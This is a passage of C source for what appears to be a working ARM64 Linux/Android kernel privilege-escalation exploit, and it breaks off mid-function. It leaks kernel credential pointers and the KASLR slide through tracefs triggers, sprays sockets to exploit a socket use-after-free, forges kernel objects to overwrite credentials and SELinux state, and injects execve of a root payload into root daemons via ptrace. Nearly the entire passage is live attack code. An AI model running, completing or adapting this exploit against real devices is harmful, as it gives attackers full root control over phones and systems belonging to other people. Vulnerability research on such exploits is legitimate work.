				memcpy(&rreq, p + off + 28, 8);
				if (rreq != KP_CRED_REQ_BYTES)
					continue;
				if ((rcs & (KP_KASLR_ALIGN - 1)) != want)
					continue;
				if (!kernel_ptr_ok((unsigned long)rptr))
					continue;
				cred = (unsigned long)rptr;
				cs = (unsigned long)rcs;
			}
		}
		if (!cred)
			continue;
	}
	(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		       "!enable_event:kmem:kmem_cache_alloc");
	if (!cred) {
		fprintf(stderr, "[S] cred leak missed after %d retries\n", tries);
		(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
			       "!enable_event:sock:inet_sock_set_state");
		(void)tf_write("/sys/kernel/tracing/tracing_on", "0");
		return -1;
	}
	*cred_out = cred;
	*slide_out = cs - (KP_PREPARE_CREDS + KP_PREPARE_CREDS_CALLSITE_OFF);
	return 0;
}

/*
 * Decode sock:inet_sock_set_state from all per-CPU raw buffers.
 * Only the converted parent sfd emits family=AF_INET, TCP_CLOSE(7) ->
 * TCP_LISTEN(10) with sport = UAR466_BASE_PORT + group.  Its 32 accepted
 * children also emit SYN_RECV(3) -> ESTABLISHED(1) with the same sport;
 * using that event overwrites the parent with a child address.
 */
static int trace_collect_map(int made)
{
	int cpu, count = 0, seen = 0, bad = 0;

	memset(g_map_addr, 0, sizeof(g_map_addr));
	g_oracle_n = 0;
	for (cpu = 0; cpu < 16; cpu++) {
		size_t n = tf_drain_cpu(cpu, g_trace_buf, 64U << 20);
		size_t page;
		/* (Trigger creation runs without mm_page_alloc noise.) */
		for (page = 0; page + 4096 <= n; page += 4096) {
			unsigned char *p = g_trace_buf + page;
			uint32_t commit;
			size_t off;
			memcpy(&commit, p + 8, 4);
			if (commit > 4080)
				continue;
			for (off = 16; off + 4 <= 16 + commit; off += 4) {
				uint32_t hdr, newstate, oldst = 0;
				uint16_t eid, sport, family;
				uint64_t sk;
				int g;
				memcpy(&hdr, p + off, 4);
				if ((hdr & 0x1f) == 0)
					continue;
				if (off + 4 + (size_t)(hdr & 0x1f) * 4 >
				    16 + commit)
					continue;
				memcpy(&eid, p + off + 4, 2);
				if (eid != KP_EVENT_INET_SOCK_SET_STATE)
					continue;
				memcpy(&sk, p + off + 12, 8);
				memcpy(&oldst, p + off + 20, 4);
				memcpy(&newstate, p + off + 24, 4);
				memcpy(&sport, p + off + 28, 2);
				memcpy(&family, p + off + 32, 2);
				/*
				 * The converted parent sfd emits CLOSE->LISTEN after
				 * IPV6_ADDRFORM/connect(AF_UNSPEC)/bind/listen.  Each
				 * accepted child also emits SYN_RECV->ESTABLISHED with
				 * the same sport (AF_INET), and would overwrite the
				 * parent slot with a child tcp6_sock address.  Only the
				 * LISTEN event is the parent.
				 */
				if (newstate != 10 || family != 2)
					continue;
				if (sport < UAR466_BASE_PORT ||
				    sport >= UAR466_BASE_PORT + made)
					continue;
				seen++;
				if (!kernel_ptr_ok((unsigned long)sk) ||
				    (((unsigned long)sk & KP_BASE_MASK) %
				     kp_object_bytes_for_modulo()) ||
				    (((unsigned long)sk & KP_BASE_MASK) >=
				     KP_TCPV6_OBJECT_BYTES *
				     KP_TCPV6_OBJECTS_PER_SLAB)) {
					if (bad < 8)
						fprintf(stderr,
							"[S] bad sport=%u sk=%lx oldst=%u\n",
							sport, (unsigned long)sk,
							(unsigned)oldst);
					bad++;
					continue;
				}
				g = sport - UAR466_BASE_PORT;
				g_map_addr[g] = (unsigned long)sk;
			}
		}
	}
	(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		       "!enable_event:sock:inet_sock_set_state");
	(void)tf_write("/sys/kernel/tracing/events/kmem/rss_stat/trigger",
		       "!enable_event:kmem:mm_page_alloc");
	(void)tf_write("/sys/kernel/tracing/tracing_on", "0");
	/* Keep enough room for post-map mm_page_alloc records. */
	(void)tf_write("/sys/kernel/tracing/buffer_size_kb", "65536");
	for (cpu = 0; cpu < made; cpu++)
		if (g_map_addr[cpu])
			count++;
	fprintf(stderr, "[S] map records=%d bad=%d mapped=%d\n",
		seen, bad, count);
	fflush(stderr);
	return count;
}

static int trace_pick_group(int made, unsigned long *skaddr_out)
{
	int i, j, best = -1, best_count = -1;

	for (i = 0; i < made; i++) {
		unsigned long page;
		int count = 0;
		if (!g_map_addr[i])
			continue;
		page = g_map_addr[i] & ~KP_BASE_MASK;
		for (j = 0; j < made; j++)
			if (g_map_addr[j] &&
			    (g_map_addr[j] & ~KP_BASE_MASK) == page)
				count++;
		if (count > best_count) {
			best_count = count;
			best = i;
		}
	}
	if (best < 0)
		return -1;
	*skaddr_out = g_map_addr[best];
	return best;
}

struct inject_regs {
	unsigned long regs[31];
	unsigned long sp;
	unsigned long pc;
	unsigned long pstate;
};

static int inject_read_remote(pid_t pid, unsigned long addr, void *buf,
			      size_t len)
{
	struct iovec local = { buf, len };
	struct iovec remote = { (void *)addr, len };

	return process_vm_readv(pid, &local, 1, &remote, 1, 0) ==
	       (ssize_t)len ? 0 : -1;
}

static int inject_write_remote(pid_t pid, unsigned long addr,
			       const void *buf, size_t len)
{
	const unsigned char *bytes = buf;
	size_t done = 0;

	while (done < len) {
		unsigned long at = addr + done;
		size_t left = len - done;

		if (left >= 8 && (at & 7U) == 0) {
			unsigned long v = 0;
			memcpy(&v, bytes + done, 8);
			if (ptrace(PTRACE_POKEDATA, pid, (void *)at,
				   (void *)v) < 0)
				return -1;
			done += 8;
			continue;
		}
		if ((at & 7U) == 0) {
			unsigned long v = 0;
			size_t c = left < 8 ? left : 8;
			memcpy(&v, bytes + done, c);
			if (ptrace(PTRACE_POKEDATA, pid, (void *)at,
				   (void *)v) < 0)
				return -1;
			done += c;
			continue;
		}
		{
			unsigned long base = at & ~7UL;
			size_t off = at - base;
			size_t c = 8 - off;
			unsigned long v;
			if (c > left)
				c = left;
			errno = 0;
			v = (unsigned long)ptrace(PTRACE_PEEKDATA, pid,
						  (void *)base, 0);
			if (errno != 0)
				return -1;
			memcpy((unsigned char *)&v + off, bytes + done, c);
			if (ptrace(PTRACE_POKEDATA, pid, (void *)base,
				   (void *)v) < 0)
				return -1;
			done += c;
		}
	}
	return 0;
}

static unsigned long inject_find_svc(pid_t pid)
{
	char path[64], line[512];
	FILE *maps;
	unsigned long found = 0;
	unsigned char *buf = malloc(1U << 20);

	if (!buf)
		return 0;
	snprintf(path, sizeof(path), "/proc/%d/maps", (int)pid);
	maps = fopen(path, "r");
	if (!maps) {
		free(buf);
		return 0;
	}
	while (fgets(line, sizeof(line), maps)) {
		unsigned long start, end;
		char perms[8];
		if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) < 3 ||
		    !strchr(perms, 'x'))
			continue;
		if (end - start > (1UL << 24))
			end = start + (1UL << 24);
		while (start < end && !found) {
			size_t chunk = end - start;
			size_t i;
			if (chunk > (1U << 20))
				chunk = 1U << 20;
			if (inject_read_remote(pid, start, buf, chunk) != 0)
				break;
			for (i = 0; i + 4 <= chunk; i += 4) {
				uint32_t w;
				memcpy(&w, buf + i, 4);
				if (w == 0xd4000001U) {
					found = start + i;
					break;
				}
			}
			start += chunk;
		}
		if (found)
			break;
	}
	fclose(maps);
	free(buf);
	return found;
}

static int inject_execve(pid_t pid, const char *path, char *const argv[])
{
	int status = 0;
	struct inject_regs regs;
	struct iovec iov = { &regs, sizeof(regs) };
	unsigned long gadget, remote, path_addr, argv_addr;
	unsigned char *blob;
	size_t total, off = 0, argc = 0, i;
	unsigned long arg_addrs[16];

	memset(&regs, 0, sizeof(regs));
	if (ptrace(PTRACE_ATTACH, pid, 0, 0) != 0)
		return -1;
	if (waitpid(pid, &status, 0) < 0 ||
	    ptrace(PTRACE_GETREGSET, pid, (void *)NT_PRSTATUS, &iov) != 0) {
		(void)ptrace(PTRACE_DETACH, pid, 0, 0);
		return -1;
	}
	gadget = inject_find_svc(pid);
	if (!gadget) {
		(void)ptrace(PTRACE_DETACH, pid, 0, 0);
		return -1;
	}
	total = (strlen(path) + 1 + 7U) & ~7UL;
	while (argv[argc] && argc < 15)
		argc++;
	for (i = 0; i < argc; i++)
		total += (strlen(argv[i]) + 1 + 7U) & ~7UL;
	total = (total + 7U) & ~7UL;
	{
		size_t argv_off = total;
		total += (argc + 1) * 8;
		if (total > 0x1800) {
			(void)ptrace(PTRACE_DETACH, pid, 0, 0);
			return -1;
		}
		blob = calloc(1, total);
		if (!blob) {
			(void)ptrace(PTRACE_DETACH, pid, 0, 0);
			return -1;
		}
		remote = (regs.sp - 0x2000U) & ~7UL;
		path_addr = remote;
		memcpy(blob, path, strlen(path) + 1);
		off = (strlen(path) + 1 + 7U) & ~7UL;
		for (i = 0; i < argc; i++) {
			arg_addrs[i] = remote + off;
			memcpy(blob + off, argv[i], strlen(argv[i]) + 1);
			off += (strlen(argv[i]) + 1 + 7U) & ~7UL;
		}
		for (i = 0; i < argc; i++)
			memcpy(blob + argv_off + i * 8, &arg_addrs[i], 8);
		argv_addr = remote + argv_off;
		if (inject_write_remote(pid, remote, blob, total) != 0) {
			free(blob);
			(void)ptrace(PTRACE_DETACH, pid, 0, 0);
			return -1;
		}
		free(blob);
	}
	regs.regs[0] = path_addr;
	regs.regs[1] = argv_addr;
	regs.regs[2] = 0;
	regs.regs[8] = 221;
	regs.pc = gadget;
	if (ptrace(PTRACE_SETREGSET, pid, (void *)NT_PRSTATUS, &iov) != 0) {
		(void)ptrace(PTRACE_DETACH, pid, 0, 0);
		return -1;
	}
	(void)ptrace(PTRACE_DETACH, pid, 0, 0);
	return 0;
}

static int read_status_field(pid_t pid, int *uid, int *seccomp,
			     char *name, size_t name_sz)
{
	char path[64], line[512];
	FILE *f;
	int got_uid = -1, got_sec = -1;

	snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
	f = fopen(path, "r");
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "Name:", 5)) {
			(void)sscanf(line + 5, "%*[ \t]%63s", name);
		} else if (!strncmp(line, "Uid:", 4)) {
			(void)sscanf(line + 4, "%d", &got_uid);
		} else if (!strncmp(line, "Seccomp:", 8)) {
			(void)sscanf(line + 8, "%d", &got_sec);
		}
	}
	fclose(f);
	*uid = got_uid;
	*seccomp = got_sec;
	return 0;
}

static int marker_ready(const char *path)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	char b[256];
	int n;
	if (fd < 0)
		return 0;
	n = (int)read(fd, b, sizeof(b) - 1);
	close(fd);
	if (n <= 0)
		return 0;
	b[n] = 0;
	return strstr(b, "listen=ok") != NULL;
}

static int root_via_ptrace(void)
{
	static const char *preferred[] = {
		"ueventd", "update_engine", "msm_irqbalance",
		"nt_key_monitor", "qcom-system-daemon"
	};
	const char *payload = getenv("UAR466_PAYLOAD_PATH");
	const char *marker = "/data/local/tmp/ROOTED_FLAG";
	char *argv[3];
	pid_t me = getpid();
	unsigned int pass;

	if (!payload || !*payload)
		payload = "/data/local/tmp/root_payload";
	argv[0] = (char *)payload;
	argv[1] = "--serve";
	argv[2] = NULL;
	unlink(marker);
	for (pass = 0; pass < 2; pass++) {
		DIR *d = opendir("/proc");
		struct dirent *e;
		if (!d)
			return -1;
		while ((e = readdir(d)) != NULL) {
			pid_t pid;
			char *end;
			char name[64] = { 0 }, cmdline[256] = { 0 };
			int uid = -1, sec = -1, matched = 0;
			FILE *f;
			ssize_t sz;
			unsigned int i;
			if (e->d_name[0] < '0' || e->d_name[0] > '9')
				continue;
			pid = (pid_t)strtol(e->d_name, &end, 10);
			if (*end || pid <= 1 || pid == me)
				continue;
			read_status_field(pid, &uid, &sec, name, sizeof(name));
			if (uid != 0 || sec != 0 || !strcmp(name, "adbd") ||
			    !strcmp(name, "init"))
				continue;
			{
				char p[64];
				snprintf(p, sizeof(p), "/proc/%d/cmdline", (int)pid);
				f = fopen(p, "r");
				if (!f)
					continue;
				sz = fread(cmdline, 1, sizeof(cmdline) - 1, f);
				fclose(f);
			}
			if (sz <= 0)
				continue;
			for (i = 0; i < sizeof(preferred) / sizeof(preferred[0]); i++)
				if (!strcmp(name, preferred[i])) {
					matched = 1;
					break;
				}
			if ((pass == 0 && !matched) || (pass == 1 && matched))
				continue;
			fprintf(stderr, "[P] try pid=%d name=%s cmd=%s\n",
				(int)pid, name, cmdline);
			fflush(stderr);
			if (inject_execve(pid, payload, argv) == 0) {
				usleep(300000);
				if (marker_ready(marker)) {
					fprintf(stderr, "[P] PWNED pid=%d name=%s\n",
						(int)pid, name);
					closedir(d);
					return 0;
				}
			}
		}
		closedir(d);
	}
	return -1;
}

static int parse_ints(const char *s, int n, int32_t *out, int maxn)
{
	int cnt = 0;
	int i = 0;
	while (i < n && cnt < maxn) {
		char *end;
		long v;
		while (i < n && (s[i] == ' ' || s[i] == '\t' || s[i] == '\n' || s[i] == '\r'))
			i++;
		if (i >= n)
			break;
		v = strtol(s + i, &end, 10);
		if (end == s + i)
			break;
		out[cnt++] = (int32_t)v;
		i = (int)(end - s);
	}
	return cnt;
}
static int read_ctl(char *raw, int cap, int32_t *vals, int maxn)
{
	int f = open("/proc/sys/debug/exception-trace", O_RDONLY);
	int n;
	if (f < 0)
		return -1;
	n = (int)read(f, raw, (size_t)cap);
	close(f);
	if (n <= 0)
		return -1;
	raw[n] = 0;
	return parse_ints(raw, n, vals, maxn);
}
static int *g_pool;
static int g_npool;
static int g_pi;
static int pool_trigger(unsigned long target, uint32_t amt)
{
	int fd;
	if (g_pi >= g_npool)
		return -1;
	fd = g_pool[g_pi++];
	fprintf(stderr, "[P] i=%d tgt=%lx amt=%u\n", g_pi - 1, target, amt);
	build_write_payload(target, amt);
	uds_send_all(g_pl);
	close_via_thread(fd, 0);
	usleep(40000);
	return 0;
}
static unsigned long g_ctldata;
static int rd32_any(unsigned long *cur, unsigned long X, uint32_t *out)
{
	uint32_t ol = (uint32_t)*cur;
	uint32_t oh = (uint32_t)(*cur >> 32);
	uint32_t nl = (uint32_t)X;
	uint32_t nh = (uint32_t)(X >> 32);
	int p;
	char raw[8192];
	int32_t vals[16];
	if (ol != nl)
		pool_trigger(g_ctldata, ol - nl);
	if (oh != nh)
		pool_trigger(g_ctldata + KP_OFF_CTL_DATA_HI, oh - nh);
	for (p = 0; p < 6; p++) {
		int nv = read_ctl(raw, sizeof(raw), vals, 16);
		if (nv >= 1) {
			*out = (uint32_t)vals[0];
			*cur = X;
			return 0;
		}
		usleep(50000);
	}
	return -1;
}
static int rd32(unsigned long *cur, unsigned long X, uint32_t *out, int want_big)
{
	uint32_t ol = (uint32_t)*cur;
	uint32_t oh = (uint32_t)(*cur >> 32);
	uint32_t nl = (uint32_t)X;
	uint32_t nh = (uint32_t)(X >> 32);
	int t;
	int p;
	for (t = 0; t < 5; t++) {
		char raw[8192];
		int32_t vals[16];
		int nv = 0;
		if (ol != nl)
			pool_trigger(g_ctldata, ol - nl);
		if (oh != nh)
			pool_trigger(g_ctldata + KP_OFF_CTL_DATA_HI, oh - nh);
		for (p = 0; p < 10; p++) {
			nv = read_ctl(raw, sizeof(raw), vals, 16);
			if (p < 2) {
				fprintf(stderr, "[D] t=%d X=%lx nv=%d", t, X, nv);
				if (nv >= 1)
					fprintf(stderr, " v0=%d raw='%.20s'", (int)vals[0], raw);
				fprintf(stderr, "\n");
			}
			if (nv >= 1) {
				if (want_big ? ((uint32_t)vals[0] > 0x10000U) : ((uint32_t)vals[0] != 0)) {
					*out = (uint32_t)vals[0];
					*cur = X;
					return 0;
				}
			}
			usleep(50000);
		}
	}
	return -1;
}
static int kernel_params_complete(void)
{
	return KP_KASLR_ALIGN != 0 && KP_KASLR_MAX_SLIDE != 0 &&
	       KP_BASE_MASK != 0 && KP_DIRECT_MAP_BASE != 0 &&
	       KP_PAGE_OFFSET != 0 && KP_SKB_BAD_HEAD != 0 &&
	       KP_EVENT_INET_SOCK_SET_STATE != 0 &&
	       KP_EVENT_KMEM_CACHE_ALLOC != 0 &&
	       KP_EVENT_MM_PAGE_ALLOC != 0 && KP_MEMSTART_ALIGN != 0 &&
	       KP_UDS_ORDER != 0 && KP_UDS_GFP != 0 &&
	       KP_UDS_HEADER_LEN != 0 && KP_TCPV6_REQ_BYTES != 0 &&
	       KP_PREPARE_CREDS_CALLSITE_OFF != 0 &&
	       KP_CRED_REQ_BYTES != 0 &&
	       KP_INIT_TASK != 0 && KP_PREPARE_CREDS != 0 &&
	       KP_SOCK_RFREE_JT != 0 && KP_SOCK_WFREE_JT != 0 &&
	       KP_CTL_ENTRY != 0 && KP_CTL_DATA != 0 &&
	       KP_SELINUX_STATE != 0 && KP_PERCPU_KDE_REF_COUNT != 0 &&
	       KP_ANCHOR_M_NEXT_CJT != 0 &&
	       KP_ANCHOR_CS_START_CJT != 0 &&
	       KP_ANCHOR_BIT_WAIT_E80 != 0 &&
	       KP_ANCHOR_SHOW_MAP_CJT != 0 &&
	       KP_ANCHOR_SHOW_SMAP_CJT != 0 &&
	       KP_ANCHOR_SELINUX_SK_FREE_CJT != 0 &&
	       KP_ANCHOR_MOUNT_LOCK != 0 &&
	       KP_ANCHOR_RENAME_LOCK4 != 0 &&
	       KP_OFF_TASK_TASKS != 0 && KP_OFF_TASK_TASKS_PREV != 0 &&
	       KP_OFF_TASK_CRED != 0 && KP_OFF_CRED_UID != 0 &&
	       KP_OFF_CRED_GID != 0 && KP_OFF_CRED_EUID != 0 &&
	       KP_OFF_CRED_EGID != 0 && KP_OFF_CRED_FSUID != 0 &&
	       KP_OFF_CRED_FSGID != 0 && KP_OFF_CRED_CAP_PRM != 0 &&
	       KP_OFF_CRED_CAP_EFF != 0 && KP_OFF_CTL_DATA != 0 &&
	       KP_OFF_CTL_DATA_HI != 0 &&
	       KP_OFF_SOCK_RMEM_ALLOC != 0 &&
	       KP_OFF_SOCK_SK_PROT != 0 &&
	       KP_OFF_SOCK_SK_FORWARD_ALLOC != 0 &&
	       KP_OFF_SOCK_SK_WMEM_ALLOC != 0 &&
	       KP_OFF_PROTO_MEMORY_ALLOCATED != 0 &&
	       KP_OFF_PROTO_PER_CPU_FW_ALLOC != 0 &&
	       KP_OFF_SKB_SK != 0 && KP_OFF_SKB_DESTRUCTOR != 0 &&
	       KP_OFF_SKB_TRUESIZE != 0 && KP_OFF_SKB_USERS != 0 &&
	       KP_OFF_SKB_HEAD != 0 && KP_OFF_SKB_END != 0 &&
	       KP_OFF_SKB_CLONED != 0 &&
	       KP_OFF_SKB_ACTIVE_EXTENSIONS != 0 &&
	       KP_OFF_SKB_FCLONE_REF != 0 &&
	       KP_OFF_SKB_SHINFO_DATAREF != 0 &&
	       KP_OFF_IPV6_PINFO_ACL != 0 &&
	       KP_OFF_IPV6_PINFO_OPT != 0 &&
	       KP_OFF_IPV6_PINFO_PKTOPTIONS != 0 &&
	       KP_OFF_IPV6_PINFO_RXPMTU != 0 &&
	       KP_TCPV6_OBJECT_BYTES != 0 &&
	       KP_TCPV6_OBJECTS_PER_SLAB != 0 &&
	       KP_OFF_TCP6_PINFO != 0 &&
	       KP_OFF_FAKE_SKB != 0 && KP_OFF_FAKE_SHINFO != 0 &&
	       KP_OFF_FAKE_SOCK != 0 && KP_OFF_FAKE_PROTO != 0 &&
	       KP_OFF_FAKE_DUMMY != 0;
}

int main(int argc, char **argv)
{
	if (!kernel_params_complete()) {
		fprintf(stderr,
			"kernel_params.h is a template: fill in every zero target-kernel parameter before running.\n"
			"ARM64 (AArch64) is the only supported architecture.\n");
		return 1;
	}
	int phase = (argc > 1) ? atoi(argv[1]) : 0;
	int par[NT];
	int ch[NT][NCH];
	int made = 0;
	int i;
	int k;
	char *log;
	int wr = 0;
	int found_i;
	int found_k;
	unsigned long np = 0;
	int rot;
	int t;
	int safe_mode = getenv("UAR466_SAFE_WAIT_MAP") != NULL;
	int safe_i = -1;
	unsigned long safe_skaddr = 0;
	unsigned long safe_slide = 0;

	if (safe_mode) {
		g_cred = 0;
		if (trace_cred_and_slide(&g_cred, &safe_slide) < 0) {
			fprintf(stderr, "[S] cred/slide leak failed\n");
			return 1;
		}
		if ((safe_slide & (KP_KASLR_ALIGN - 1)) ||
		    safe_slide > KP_KASLR_MAX_SLIDE) {
			fprintf(stderr, "[S] bad slide %lx\n", safe_slide);
			return 1;
		}
		fprintf(stderr, "[S] cred=%lx slide=%lx\n", g_cred,
			safe_slide);
	}
	for (i = 0; i < NT; i++) {
		par[i] = -1;
		for (k = 0; k < NCH; k++)
			ch[i][k] = -1;
	}
	for (i = 0; i < NT; i++) {
		if (make_trigger((uint16_t)(UAR466_BASE_PORT + i), &par[i], ch[i], NCH))
			break;
		made++;
		if ((made & 15) == 0)
			fprintf(stderr, "[X] made=%d\n", made);
	}
	fprintf(stderr, "[X] triggers=%d\n", made);
	if (made < 8)
		return 1;
	if (safe_mode) {
		int mapped = trace_collect_map(made);
		safe_i = trace_pick_group(made, &safe_skaddr);
		if (safe_i < 0 || !safe_skaddr ||
		    (safe_skaddr & KP_BASE_MASK) % kp_object_bytes_for_modulo()) {
			fprintf(stderr, "[S] map failed mapped=%d best=%d\n",
				mapped, safe_i);
			return 1;
		}
		fprintf(stderr,
			"[S] mapped=%d map group=%d skaddr=%lx slide=%lx cpu=%d\n",
			mapped, safe_i, safe_skaddr, safe_slide, g_trace_cpu);
		{
			int distinct = 0, hit = 0, full_hit = 0;
			for (i = 0; i < made; i++) {
				unsigned long pg;
				int first = 1, j, cnt = 0;
				if (!g_map_addr[i])
					continue;
				pg = g_map_addr[i] & ~KP_BASE_MASK;
				for (j = 0; j < i; j++)
					if (g_map_addr[j] &&
					    (g_map_addr[j] & ~KP_BASE_MASK) == pg) {
						first = 0;
						break;
					}
				if (!first)
					continue;
				distinct++;
				for (j = 0; j < made; j++)
					if (g_map_addr[j] &&
					    (g_map_addr[j] & ~KP_BASE_MASK) == pg)
						cnt++;
				if (oracle_has(pg)) {
					hit++;
					if (cnt == KP_TCPV6_OBJECTS_PER_SLAB)
						full_hit++;
				}
			}
			fprintf(stderr,
				"[O] order3_alloc=%d mapped_pages=%d oracle_hit=%d full_hit=%d\n",
				g_oracle_n, distinct, hit, full_hit);
			{
				unsigned long cand[32];
				int ccnt[32];
				int nc = 0, a, b;
				for (i = 0; i < made; i++) {
					unsigned long pg;
					int first = 1, j;
					if (!g_map_addr[i])
						continue;
					pg = g_map_addr[i] & ~KP_BASE_MASK;
					for (j = 0; j < i; j++)
						if (g_map_addr[j] &&
						    (g_map_addr[j] & ~KP_BASE_MASK) == pg)
							first = 0;
					if (!first)
						continue;
					for (j = 0; j < g_oracle_n; j++) {
						unsigned long d = g_oracle_pages[j] - pg;
						if (d & (KP_MEMSTART_ALIGN - 1))
							continue;
						for (a = 0; a < nc; a++)
							if (cand[a] == d)
								break;
						if (a == nc && nc < 32) {
							cand[nc] = d;
							ccnt[nc] = 0;
							nc++;
						}
						if (a < nc)
							ccnt[a]++;
					}
				}
				for (a = 0; a < nc; a++)
					for (b = a + 1; b < nc; b++)
						if (ccnt[b] > ccnt[a]) {
							unsigned long td = cand[a];
							int tc = ccnt[a];
							cand[a] = cand[b];
							ccnt[a] = ccnt[b];
							cand[b] = td;
							ccnt[b] = tc;
						}
				for (a = 0; a < nc && a < 4; a++)
					fprintf(stderr,
						"[O] memstart cand=%lx count=%d\n",
						cand[a], ccnt[a]);
			}
			fflush(stderr);
		}
		if (getenv("UAR466_ORACLE_DRY"))
			return 0;
		if (calibrate_memstart_sockets() < 0) {
			fprintf(stderr,
				"[O] socket memstart calibration failed; UDS fallback will run\n");
			fflush(stderr);
		}
	}
	if (getenv("UAR466_PAUSE_AFTER_TRIGGERS")) {
		fprintf(stderr, "[T] triggers ready; pausing for mapping\n");
		fflush(stderr);
		sleep(60);
		return 0;
	}
	dump_slab("trig");
	dump_buddy("trig");
	for (i = 0; i < NWORK; i++) {
		pthread_t th;
		w_fd[i] = -1;
		if (pipe(w_ctl[i])) {
			w_ctl[i][0] = w_ctl[i][1] = -1;
			continue;
		}
		pthread_create(&th, NULL, worker_main, (void *)(long)i);
		pthread_detach(th);
	}
	fprintf(stderr, "[X] pool=%d\n", NWORK);
	for (i = 0; i < made; i++) {
		close(par[i]);
		par[i] = -1;
	}
	if (safe_mode) {
		fprintf(stderr,
			"[S] parents closed; oracle respray loop handles release timing\n");
	} else {
		usleep(1000000);
		fprintf(stderr, "[X] parents closed\n");
	}
	dump_slab("par");
	dump_buddy("par");
	{
		int s;
		int rcv = 1 << 21;
		unsigned char *spk = malloc(UDS_LEN);
		int sent;
		if (!spk)
			return 1;
		if (safe_mode) {
			g_pl = spk;
			g_B = safe_skaddr & ~KP_BASE_MASK;
			g_slide = safe_slide;
			/*
			 * Arm the initial UDS pages with the real cap target,
			 * not a no-op, so even an unchanged page writes.
			 */
			if (g_cred)
				build_safe_rfree_write(g_cred +
						       KP_OFF_CRED_CAP_EFF);
			else
				build_safe_rfree_write(g_B + KP_OFF_FAKE_DUMMY);
		} else {
			fill_dgram_pattern(spk, UDS_LEN, phase);
		}
		uds_used = 0;
		for (s = 0; s < UDS_PAIRS; s++) {
			int sv[2];
			if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv))
				break;
			setsockopt(sv[0], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
			setsockopt(sv[1], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
			uds_sv[s][0] = sv[0];
			uds_sv[s][1] = sv[1];
			uds_cnt[s] = 0;
			uds_used++;
		}
		sent = uds_send_all(spk);
		fprintf(stderr, "[X] uds=%d pairs=%d\n", sent, uds_used);
		dump_slab("uds");
		dump_buddy("uds");
	}
	log = malloc(1 << 18);
	if (!log)
		return 1;
	(void)read_klog(log, 1 << 18);
	found_i = -1;
	if (safe_mode) {
		found_i = safe_i;
		found_k = -1;
		np = safe_skaddr + KP_OFF_TCP6_PINFO;
		fprintf(stderr, "[S] using mapped group %d np=%lx\n",
			found_i, np);
	} else {
		int closed = 0;
		int prevm = count_sub(log, "1234575c");
		rot = 0;
		for (t = 0; t < made && found_i < 0; t++) {
			i = (rot + t) % made;
			for (k = 0; k < 1; k++) {
				int nn;
				if (ch[i][k] < 0)
					continue;
				w_fd[wr] = ch[i][k];
				if (w_ctl[wr][1] >= 0)
					(void)write(w_ctl[wr][1], "x", 1);
				wr = (wr + 1) % NWORK;
				usleep(8000);
				ch[i][k] = -1;
				closed++;
				nn = read_klog(log, 1 << 18);
				if (nn > 0 && count_sub(log, "1234575c") > prevm) {
					char *t2 = malloc(1 << 16);
					usleep(30000);
					if (t2) {
						int n2 = read_klog(t2, 1 << 16);
						if (n2 > 0) {
							size_t l1 = strlen(log);
							size_t room = (1 << 18) - l1 - 1;
							if (room > (size_t)n2)
								room = (size_t)n2;
							memcpy(log + l1, t2, room);
							log[l1 + room] = 0;
						}
						free(t2);
					}
					np = parse_last_u64(log, "x20:");
					found_i = i;
					found_k = k;
					fprintf(stderr, "[M] marker hit i=%d k=%d np=%lx closed=%d\n",
						i, k, (unsigned long)np, closed);
					break;
				}
				if ((closed & 31) == 0)
					fprintf(stderr, "[S] closed=%d\n", closed);
			}
		}
	}
	if (found_i < 0) {
		fprintf(stderr, "[X] no marker hit\n");
		return 0;
	}
	{
		int kk;
		int pool[64];
		int npool = 0;
		unsigned long B = np & ~KP_BASE_MASK;
		unsigned long slide = 0;
		unsigned char *pl = calloc(1, UDS_LEN);
		unsigned long init_t = KP_INIT_TASK + slide;
		unsigned long ctl = KP_CTL_ENTRY + slide;
		unsigned long ctldata = ctl + KP_OFF_CTL_DATA;
		unsigned long cur_data = KP_CTL_DATA + slide;
		unsigned long cred = 0;
		if (!pl)
			return 1;
		{
			unsigned long off = np & KP_BASE_MASK;
			int jj;
			int pinfo_ok = 0;
			for (jj = 0; jj < KP_TCPV6_OBJECTS_PER_SLAB; jj++)
				if (off == (unsigned long)jj * KP_TCPV6_OBJECT_BYTES +
					   KP_OFF_TCP6_PINFO)
					pinfo_ok = 1;
			if (!np || !pinfo_ok) {
				fprintf(stderr, "[X] np not a pinfo pointer: %lx\n",
					np);
				return 1;
			}
		}
		if (safe_mode) {
			slide = safe_slide;
		} else {
			const char *slide_env = getenv("UAR466_SLIDE");
			if (slide_env && *slide_env)
				slide = strtoul(slide_env, NULL, 0);
			else if (find_slide_from_log(log, &slide) < 0) {
				fprintf(stderr, "[X] no slide anchor\n");
				return 1;
			}
		}
		init_t = KP_INIT_TASK + slide;
		ctl = KP_CTL_ENTRY + slide;
		ctldata = ctl + KP_OFF_CTL_DATA;
		cur_data = KP_CTL_DATA + slide;
		for (kk = 0; kk < NCH; kk++) {
			if (kk == found_k)
				continue;
			if (ch[found_i][kk] >= 0 && npool < 64)
				pool[npool++] = ch[found_i][kk];
		}
		fprintf(stderr, "[X] hit B=%lx slide=%lx pool=%d\n", B, slide, npool);
		if ((slide & (KP_KASLR_ALIGN - 1)) || slide > KP_KASLR_MAX_SLIDE) {
			fprintf(stderr, "[X] bad slide\n");
			return 1;
		}
		if (npool < 10) {
			fprintf(stderr, "[X] pool too small\n");
			return 1;
		}
		/*
		 * Optional research gate: stop after the oops leak, before any
		 * arbitrary-write stage.  Create the named file to continue.
		 */
		{
			const char *gate = getenv("UAR466_LEAK_GATE");
			if (gate && *gate) {
				fprintf(stderr, "[L] leak gate: waiting for %s\n", gate);
				fflush(stderr);
				while (access(gate, F_OK) != 0)
					sleep(1);
				fprintf(stderr, "[L] leak gate released\n");
				fflush(stderr);
			}
		}
		g_pl = pl;
		g_B = B;
		g_slide = slide;
		g_pool = pool;
		g_npool = npool;
		g_pi = 0;
		g_ctldata = ctldata;
		if (safe_mode) {
			struct safe_page {
				unsigned long page;
				int idx;
				int count;
			} pages[NT];
			unsigned long selinux = KP_SELINUX_STATE + slide;
			unsigned long long capv = 0;
